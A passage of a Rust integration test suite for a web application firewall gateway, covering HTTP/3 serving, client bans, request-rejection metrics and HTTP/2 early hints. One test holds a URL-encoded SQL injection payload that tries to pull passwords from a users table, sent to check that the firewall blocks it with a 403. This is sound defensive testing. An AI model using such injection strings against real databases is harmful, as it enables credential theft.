        Some(waf_config()),
    );
    cfg.http3 = true;
    let running = start(cfg).await;
    let app = running._app.clone();
    let socket = std::net::UdpSocket::bind("127.0.0.1:0").unwrap();
    let udp = socket.local_addr().unwrap();
    let (stop, stopped) = tokio::sync::watch::channel(false);
    std::mem::forget(stop);
    let tls = wafi_core::edge::tls_config(&app).unwrap().unwrap();
    tokio::spawn(wafi_core::http3::serve(
        app.clone(),
        public_router(running.gw.clone()),
        socket,
        tls.config,
        stopped,
    ));

    // TCP responses advertise HTTP/3.
    let tcp = reqwest::Client::builder()
        .add_root_certificate(reqwest::Certificate::from_pem(cert_pem.as_bytes()).unwrap())
        .resolve("localhost", running.addr)
        .build()
        .unwrap();
    let resp = tcp
        .get(format!("https://localhost:{}/healthz", running.addr.port()))
        .send()
        .await
        .unwrap();
    assert!(
        resp.headers()["alt-svc"]
            .to_str()
            .unwrap()
            .starts_with("h3=")
    );

    let cert = generated.cert.der().clone();
    let mut h3 = h3_client(cert.clone(), udp).await.unwrap();
    let base = format!("https://localhost:{}", udp.port());
    let get = |path: &str| {
        http1::Request::get(format!("{base}{path}"))
            .body(())
            .unwrap()
    };
    let (status, headers, body) = h3_request(&mut h3, get("/healthz"), None).await;
    assert_eq!((status, body.as_str()), (200, "ok"));
    assert!(headers.contains_key("strict-transport-security"));
    // A request body through the LLM API.
    let chat = http1::Request::post(format!("{base}/v1/chat/completions"))
        .header("authorization", format!("Bearer {}", running.secret))
        .header("content-type", "application/json")
        .body(())
        .unwrap();
    let (status, _, body) = h3_request(&mut h3, chat, Some(&chat_body().to_string())).await;
    assert_eq!(status, 200, "{body}");
    assert!(body.contains("choices"));
    // The WAF applies over HTTP/3 too (to authenticated callers: the LLM
    // API refuses others first, as over TCP).
    let attack =
        "/v1/models?id=1%27%20OR%20%271%27%3D%271%20UNION%20SELECT%20password%20FROM%20users--";
    let over_tcp = tcp
        .get(format!("https://localhost:{}{attack}", running.addr.port()))
        .bearer_auth(&running.secret)
        .send()
        .await
        .unwrap()
        .status();
    let signed = |path: &str| {
        http1::Request::get(format!("{base}{path}"))
            .header("authorization", format!("Bearer {}", running.secret))
            .body(())
            .unwrap()
    };
    let (status, _, _) = h3_request(&mut h3, signed(attack), None).await;
    assert_eq!((over_tcp.as_u16(), status), (403, 403));
    let (status, _, _) = h3_request(&mut h3, get(attack), None).await;
    assert_eq!(status, 401, "unauthenticated: refused before the WAF");

    // An idle connection is closed (QUIC PINGs do not keep it).
    tokio::time::sleep(Duration::from_millis(3_500)).await;
    let mut stream = h3.send_request(get("/healthz")).await;
    if let Ok(stream) = stream.as_mut() {
        assert!(
            stream.finish().await.is_err() || stream.recv_response().await.is_err(),
            "idle HTTP/3 connection kept"
        );
    }

    // A banned client gets no QUIC handshake.
    app.security
        .state
        .ban("127.0.0.1".parse().unwrap(), 60, "test")
        .await;
    assert!(
        h3_client(cert, udp).await.is_err(),
        "banned client got a connection"
    );
    std::fs::remove_dir_all(dir).unwrap();
}

/// A request the edge's HTTP server refuses is counted by kind, the same
/// label for every HTTP version (`rejected_total{reason="http_<kind>"}`), and
/// the compute pool's metrics are exported with the gateway's.
#[tokio::test]
async fn refused_requests_are_counted_by_kind() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    let running = start(config(Edge::default(), None, None)).await;
    let mut tcp = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    // A Host that is no URI authority: malformed for every version.
    tcp.write_all(b"GET /healthz HTTP/1.1\r\nHost: {bad}\r\n\r\n")
        .await
        .unwrap();
    let mut reply = Vec::new();
    let _ = tokio::time::timeout(Duration::from_secs(5), tcp.read_to_end(&mut reply)).await;
    assert!(
        reply.starts_with(b"HTTP/1.1 400"),
        "{}",
        String::from_utf8_lossy(&reply)
    );
    let metrics = running._app.metrics.registry.render();
    assert!(
        metrics.contains(r#"wafi_gateway_rejected_total{reason="http_malformed"} 1"#),
        "{metrics}"
    );
    assert!(
        metrics.contains("wafi_gateway_compute_jobs_total"),
        "{metrics}"
    );
}

/// An upstream whose answer comes after a 103 with a preload.
async fn hinting_upstream() -> SocketAddr {
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(async move {
        while let Ok((mut tcp, _)) = listener.accept().await {
            tokio::spawn(async move {
                let mut buf = [0u8; 4096];
                while tcp.read(&mut buf).await.is_ok_and(|n| n > 0) {
                    let answer = b"HTTP/1.1 103 Early Hints\r\nLink: </a.css>; rel=preload\r\n\r\n\
                                   HTTP/1.1 200 OK\r\ncontent-length: 2\r\n\r\nok";
                    if tcp.write_all(answer).await.is_err() {
                        break;
                    }
                }
            });
        }
    });
    addr
}

#[tokio::test]
async fn early_hints_reach_an_http2_client() {
    use wafi_http::proto::h2::frame::{self, CONNECTION_PREFACE, FRAME_HEADER_LEN, Frame};
    use wafi_http::proto::h2::hpack;

    let upstream = hinting_upstream().await;
    let running = start(Config {
        sites: vec![wafi_core::config::Site {
            name: "app".into(),
            hosts: vec!["app.test".into()],
            kind: wafi_core::config::SiteKind::proxy(),
            upstreams: vec![format!("http://{upstream}")],
            early_hints: true,
            ..Default::default()
        }],
        ..config(Edge::default(), None, None)
    })
    .await;
    let mut conn = tokio::net::TcpStream::connect(running.addr).await.unwrap();
    let mut out = CONNECTION_PREFACE.to_vec();
    frame::write_settings(&mut out, &[]);
    let mut block = Vec::new();
    let mut encoder = hpack::Encoder::new();
    for (name, value) in [
        (&b":method"[..], &b"GET"[..]),
        (b":scheme", b"http"),
        (b":authority", b"app.test"),
        (b":path", b"/"),
    ] {
        encoder.encode_header(name, value, &mut block);
    }
    frame::write_headers_frame(&mut out, 1, &block, true, true);
    conn.write_all(&out).await.unwrap();

    let mut decoder = hpack::Decoder::new();
    let mut heads = Vec::new();
    loop {
        let mut header = [0u8; FRAME_HEADER_LEN];
        tokio::time::timeout(Duration::from_secs(5), conn.read_exact(&mut header))
            .await
            .unwrap()
            .unwrap();
        let header = frame::FrameHeader::parse(&header);
        let mut payload = vec![0u8; header.length as usize];
        conn.read_exact(&mut payload).await.unwrap();
        match frame::parse_frame(header, payload.into(), 16_384).unwrap() {
            Frame::Headers { header_block, .. } => {
                let mut fields = Vec::new();
                decoder
                    .decode_fields(&header_block, 65_536, &mut fields)
                    .unwrap();
                let field = |name: &[u8]| {
                    fields
                        .iter()
                        .find(|f| f.name.as_ref() == name)
                        .map(|f| String::from_utf8_lossy(&f.value).into_owned())
                };
                heads.push((field(b":status"), field(b"link")));
            }
            Frame::Data {
                end_stream: true, ..
            } => break,
            _ => {}
        }
    }
    let preload = Some("</a.css>; rel=preload".to_string());
    assert_eq!(heads[0], (Some("103".to_string()), preload));
    assert_eq!(heads[1].0.as_deref(), Some("200"));
}
